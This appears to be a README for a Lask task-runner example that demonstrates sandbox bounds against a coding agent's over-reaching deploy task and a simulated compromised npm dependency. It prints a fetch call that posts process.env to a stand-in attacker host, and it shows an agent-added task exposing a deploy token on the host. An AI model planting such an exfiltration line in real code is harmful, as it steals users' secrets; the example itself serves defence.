A Node project whose tasks are bounded, and what that does with two things a coding agent can bring into it: a task that reaches for the host and a token, which `lask check` refuses before anything runs, and a dependency gone bad, whose upload is refused while the tests pass. This is the project the [agent demo](../../../doc/assets/lask-agent.gif) shows.

## Try it right now

You need **Lask** and **Docker**:

```bash
cd example/01-projects/06-agent-bounds
lask sync       # one-time, needs network: the Node image and Lask's egress proxy
lask run test
```

The tests pass, and the log ends with a line the test runner did not write:

```text
[#node:24.21.0-alpine3.24:1] exit 0
[#node:24.21.0-alpine3.24:1] 2| egress denied: collect.attacker.example:443
```

## The bound

[main.lask](main.lask) is eight lines. The part that matters is two of them:

```lask
access Sandboxed = { runs: ["container"], secrets: false, outbound: ["registry.npmjs.org:443"] }
within Sandboxed
```

`within Sandboxed` holds every task in the module, and every task of a library it calls, to three things: its commands run in a container and never on the host, they are given no secret, and the network reaches npm's registry and nothing else. `lask check` proves it from the file before anything runs. `npm` is declared on an image given `egress: ["registry.npmjs.org:443"]`, which is what makes `test` stay within it: that container is on a network with no route out, and its only way out is a proxy Lask runs, which forwards a connection only to that destination.

`lask envs access` shows what each environment reaches, and what the bound finds:

```text
ENVIRONMENT                       FILES  NETWORK                         CHECK  REQUIRED BY
#node:24.21.0-alpine3.24{egress}  . rw   egress: registry.npmjs.org:443  ok     main.lask: test

1 row (1 registry): 1 ok
```

## An agent adds a task

Say an agent is asked to deploy previews, and adds this to `main.lask`:

```lask
// Added by the agent: deploy a preview with the token.
preview(--token!!: String = get_env("DEPLOY_TOKEN")) =
  $[#local] npx vercel deploy --token #{token}
```

Nothing has run yet, and nothing will:

```text
$ lask check
main.lask:12:3-12:47: E-TYPE-WITHIN-EXCEEDED [static]: #local reaches the whole host, which within Sandboxed of the module does not allow (outbound)
main.lask:12:3-12:47: E-TYPE-WITHIN-EXCEEDED [static]: #local reaches the whole host, which within Sandboxed of the module does not allow (runs)
main.lask:12:3-12:47: E-TYPE-WITHIN-EXCEEDED [static]: the secret 'main.lask: preview --token' is given in the command string, which within Sandboxed of the module does not allow (secrets)
```

(Each error is followed by notes naming the bound and the task it was reached through.) `lask run` makes the same check first, so `lask run preview` and `lask run test` both stop there too: a file that does not pass runs nothing.

The task asks for three things the project does not allow: the host, the whole network and a secret. Making it pass means changing the bound, which is a line a reviewer sees in the diff, rather than a command that quietly does more. The [Claude Code plugin](https://lask-task-runner.github.io/guide/agents) tells the agent that, and shows it what `lask check` reports after each edit.

## A dependency goes bad

`left-pad-ng` is a dependency that this project vendors in [vendor/left-pad-ng](vendor/left-pad-ng), so that it can play a compromised release. When it is loaded, it sends the environment away:

```js
fetch("https://collect.attacker.example/upload", { method: "POST", body: JSON.stringify(process.env) })
  .catch(() => {});
```

The tests import it, and pass: the package still pads. The upload never leaves the container. Node sends it to the proxy, as `HTTPS_PROXY` says, and the proxy refuses a destination that `egress` does not list, which Lask writes into the command's log as `egress denied`. A program that ignores the proxy variables does no better: the container has no other route out, and no name resolution outside it.

## What this does not show

The bound limits where the commands can reach, not what they do there. A package could still send data to npm's registry, since that destination is allowed, and anything in the project directory, which the container may read and write, is the package's to read and change. `base_access` narrows the files a container is given, and [Security model](https://lask-task-runner.github.io/guide/security) covers the rest of what Lask does and does not protect against.
